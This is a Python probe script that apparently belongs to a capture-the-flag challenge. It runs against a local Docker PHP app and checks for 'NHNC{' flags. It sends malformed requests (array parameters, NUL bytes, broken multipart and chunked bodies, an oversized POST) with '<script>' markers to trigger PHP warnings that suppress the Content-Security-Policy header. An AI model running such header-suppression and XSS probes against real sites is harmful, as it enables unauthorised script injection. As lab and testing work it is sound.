#!/usr/bin/env python3
import base64
import http.client
import json
import os
import re
import socket
import subprocess
import time
import urllib.parse
from pathlib import Path


ROOT = Path(__file__).resolve().parent
APP_PORT = int(os.environ.get("APP_PORT", "28080"))
REVIEW_PORT = int(os.environ.get("REVIEW_PORT", "28081"))
APP_HOST = "127.0.0.1"
CONTAINER = "xdd-codex08-local"
MARKER = "COD103_WARNING_HEADER_MARKER"
OUT_JSON = ROOT / "103_warning_before_header_probe.json"
OUT_TXT = ROOT / "103_warning_before_header_probe.out"


def run(cmd, *, env=None, timeout=60, check=False):
    proc = subprocess.run(
        cmd,
        cwd=ROOT,
        env=env,
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        timeout=timeout,
        check=check,
    )
    return proc.returncode, proc.stdout


def docker_names():
    rc, out = run(["docker", "ps", "-a", "--format", "{{.Names}}"], timeout=15)
    if rc != 0:
        return set()
    return {line.strip() for line in out.splitlines() if line.strip()}


def docker_running(name):
    rc, out = run(["docker", "inspect", "-f", "{{.State.Running}}", name], timeout=15)
    return rc == 0 and out.strip() == "true"


def wait_http(port, path="/", timeout_s=20):
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        try:
            conn = http.client.HTTPConnection(APP_HOST, port, timeout=2)
            conn.request("GET", path)
            resp = conn.getresponse()
            resp.read(1024)
            conn.close()
            if resp.status in range(100, 600):
                return True
        except Exception:
            time.sleep(0.25)
    return False


def ensure_stack():
    preexisting = CONTAINER in docker_names()
    if docker_running(CONTAINER) and wait_http(APP_PORT, timeout_s=3):
        return {"started": False, "preexisting": True, "build_output": "already running"}

    env = os.environ.copy()
    env["APP_PORT"] = str(APP_PORT)
    env["REVIEW_PORT"] = str(REVIEW_PORT)
    rc, out = run(["bash", "02_build_run_local_stack.sh"], env=env, timeout=180)
    ready = rc == 0 and wait_http(APP_PORT, timeout_s=15)
    return {"started": ready, "preexisting": preexisting, "build_rc": rc, "build_output": out[-4000:]}


def cleanup_stack(stack):
    if stack.get("started") and not stack.get("preexisting"):
        run(["docker", "rm", "-f", CONTAINER], timeout=20)


def request(method, path, body=b"", headers=None, timeout=10, read_limit=262144):
    headers = dict(headers or {})
    conn = http.client.HTTPConnection(APP_HOST, APP_PORT, timeout=timeout)
    try:
        conn.request(method, path, body=body, headers=headers)
        resp = conn.getresponse()
        data = resp.read(read_limit)
        # Drain very small leftovers if the response happens to be larger.
        more = resp.read(1)
        return {
            "ok": True,
            "status": resp.status,
            "reason": resp.reason,
            "headers": {k.lower(): v for k, v in resp.getheaders()},
            "body": data,
            "truncated": bool(more),
        }
    except Exception as exc:
        return {"ok": False, "error": type(exc).__name__ + ": " + str(exc), "body": b"", "headers": {}}
    finally:
        try:
            conn.close()
        except Exception:
            pass


def raw_request(raw, timeout=10, read_limit=262144):
    with socket.create_connection((APP_HOST, APP_PORT), timeout=timeout) as sock:
        sock.settimeout(timeout)
        sock.sendall(raw)
        chunks = []
        total = 0
        while total < read_limit:
            try:
                chunk = sock.recv(min(65536, read_limit - total))
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
            total += len(chunk)
        data = b"".join(chunks)
    head, _, body = data.partition(b"\r\n\r\n")
    first = head.split(b"\r\n", 1)[0].decode("latin1", "replace")
    status = None
    m = re.match(r"HTTP/\S+\s+(\d+)", first)
    if m:
        status = int(m.group(1))
    headers = {}
    for line in head.split(b"\r\n")[1:]:
        if b":" in line:
            k, v = line.split(b":", 1)
            headers[k.decode("latin1", "replace").lower()] = v.strip().decode("latin1", "replace")
    return {"ok": True, "status": status, "reason": first, "headers": headers, "body": body, "truncated": total >= read_limit}


def form(fields):
    return urllib.parse.urlencode(fields, doseq=True).encode()


def summarize_body(body):
    text = body.decode("utf-8", "replace")
    return {
        "len": len(body),
        "prefix": text[:300],
        "prefix_b64": base64.b64encode(body[:512]).decode(),
        "has_marker": MARKER in text,
        "has_raw_script": "<script" in text.lower(),
        "has_php_warning": any(s in text for s in ("Warning:", "Fatal error:", "Notice:", "Deprecated:", "Parse error:")),
        "has_flag": "NHNC{" in text,
    }


def analyze(label, resp):
    headers = resp.get("headers", {})
    body = resp.get("body", b"")
    csp = headers.get("content-security-policy", "")
    summary = summarize_body(body)
    useful_no_csp_body = (not csp) and summary["len"] > 0 and (summary["has_marker"] or summary["has_raw_script"] or summary["has_php_warning"])
    raw_executable_marker = summary["has_raw_script"] and summary["has_marker"] and bool(csp) is False
    return {
        "label": label,
        "ok": resp.get("ok", False),
        "status": resp.get("status"),
        "error": resp.get("error"),
        "csp": csp,
        "xcto": headers.get("x-content-type-options", ""),
        "content_type": headers.get("content-type", ""),
        "location": headers.get("location", ""),
        "body": summary,
        "useful_no_csp_body": useful_no_csp_body,
        "raw_executable_marker": raw_executable_marker,
    }


def main():
    stack = ensure_stack()
    results = {
        "approach": "local PHP warning/header suppression probe for public routes under display_errors=STDOUT",
        "app": f"http://{APP_HOST}:{APP_PORT}",
        "marker": MARKER,
        "stack": stack,
        "cases": [],
    }
    if not wait_http(APP_PORT, timeout_s=5):
        results["error"] = "local stack not reachable"
        OUT_JSON.write_text(json.dumps(results, indent=2), encoding="utf-8")
        OUT_TXT.write_text("local stack not reachable\n", encoding="utf-8")
        return 2

    cases = [
        ("view_id_array", lambda: request("GET", "/view.php?id[]=x")),
        ("view_id_encoded_newline", lambda: request("GET", "/view.php?id=%0a" + "a" * 32)),
        ("view_carry_array", lambda: request("GET", "/view.php?id=0" * 32 + "&carry[]=x")),
        ("drop_slot_array", lambda: request("GET", "/drop.php?slot[]=x")),
        ("drop_slot_nul_string", lambda: request("GET", "/drop.php?slot=" + urllib.parse.quote(MARKER + "\x00TAIL"))),
        ("draft_arrays_urlencoded", lambda: request(
            "POST",
            "/draft.php",
            form({"name[]": MARKER + "<script>1</script>", "memo[]": MARKER, "slot[]": MARKER}),
            {"Content-Type": "application/x-www-form-urlencoded"},
        )),
        ("draft_nested_urlencoded", lambda: request(
            "POST",
            "/draft.php",
            form({"name[a]": MARKER + "<script>1</script>", "memo[b]": MARKER, "slot[c]": MARKER}),
            {"Content-Type": "application/x-www-form-urlencoded"},
        )),
        ("draft_invalid_percent", lambda: request(
            "POST",
            "/draft.php",
            (f"name={MARKER}%ZZ<script>1</script>&memo={MARKER}").encode(),
            {"Content-Type": "application/x-www-form-urlencoded"},
        )),
        ("draft_text_plain", lambda: request(
            "POST",
            "/draft.php",
            f"name={MARKER}<script>1</script>&memo={MARKER}".encode(),
            {"Content-Type": "text/plain"},
        )),
        ("draft_multipart_missing_boundary_body", lambda: request(
            "POST",
            "/draft.php",
            (f"--real\r\nContent-Disposition: form-data; name=\"name\"\r\n\r\n{MARKER}<script>1</script>\r\n--real--\r\n").encode(),
            {"Content-Type": "multipart/form-data; boundary=declared"},
        )),
        ("draft_multipart_no_boundary_header", lambda: request(
            "POST",
            "/draft.php",
            (f"--real\r\nContent-Disposition: form-data; name=\"name\"\r\n\r\n{MARKER}<script>1</script>\r\n--real--\r\n").encode(),
            {"Content-Type": "multipart/form-data"},
        )),
        ("draft_post_max_size_warning", lambda: request(
            "POST",
            "/draft.php",
            b"name=" + (MARKER + "<script>1</script>").encode() + b"&memo=" + b"A" * (8 * 1024 * 1024 + 8192),
            {"Content-Type": "application/x-www-form-urlencoded"},
            timeout=20,
        )),
        ("raw_bad_chunked_request", lambda: raw_request(
            (
                "POST /draft.php HTTP/1.1\r\n"
                f"Host: {APP_HOST}:{APP_PORT}\r\n"
                "Transfer-Encoding: chunked\r\n"
                "Content-Type: application/x-www-form-urlencoded\r\n"
                "\r\n"
                "zz\r\n"
                f"name={MARKER}<script>1</script>\r\n"
                "0\r\n\r\n"
            ).encode("latin1"),
            timeout=8,
        )),
        ("raw_overlong_request_uri", lambda: raw_request(
            (
                "GET /view.php?id=" + ("a" * 32) + "&" + ("q=" + MARKER + "<script>1</script>&") * 220
                + " HTTP/1.1\r\n"
                f"Host: {APP_HOST}:{APP_PORT}\r\n"
                "Connection: close\r\n\r\n"
            ).encode("latin1"),
            timeout=8,
        )),
    ]

    try:
        for label, func in cases:
            started = time.time()
            try:
                resp = func()
            except Exception as exc:
                resp = {"ok": False, "error": type(exc).__name__ + ": " + str(exc), "headers": {}, "body": b""}
            row = analyze(label, resp)
            row["elapsed_ms"] = int((time.time() - started) * 1000)
            results["cases"].append(row)
    finally:
        cleanup_stack(stack)

    useful = [c for c in results["cases"] if c["useful_no_csp_body"] or c["raw_executable_marker"] or c["body"]["has_flag"]]
    no_csp = [c["label"] for c in results["cases"] if not c["csp"] and c["body"]["len"] > 0]
    warnings = [c["label"] for c in results["cases"] if c["body"]["has_php_warning"]]
    results["summary"] = {
        "case_count": len(results["cases"]),
        "useful_count": len(useful),
        "useful_labels": [c["label"] for c in useful],
        "no_csp_body_labels": no_csp,
        "php_warning_labels": warnings,
        "status_counts": {},
    }
    for c in results["cases"]:
        key = str(c["status"])
        results["summary"]["status_counts"][key] = results["summary"]["status_counts"].get(key, 0) + 1

    OUT_JSON.write_text(json.dumps(results, indent=2), encoding="utf-8")
    lines = [
        f"approach={results['approach']}",
        f"app={results['app']}",
        f"case_count={results['summary']['case_count']}",
        f"status_counts={results['summary']['status_counts']}",
        f"php_warning_labels={results['summary']['php_warning_labels']}",
        f"no_csp_body_labels={results['summary']['no_csp_body_labels']}",
        f"useful_labels={results['summary']['useful_labels']}",
    ]
    for c in results["cases"]:
        lines.append(
            f"{c['label']}: status={c['status']} csp={'yes' if c['csp'] else 'no'} "
            f"warning={c['body']['has_php_warning']} marker={c['body']['has_marker']} "
            f"raw_script={c['body']['has_raw_script']} body_len={c['body']['len']} "
            f"loc={c['location']!r}"
        )
    OUT_TXT.write_text("\n".join(lines) + "\n", encoding="utf-8")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
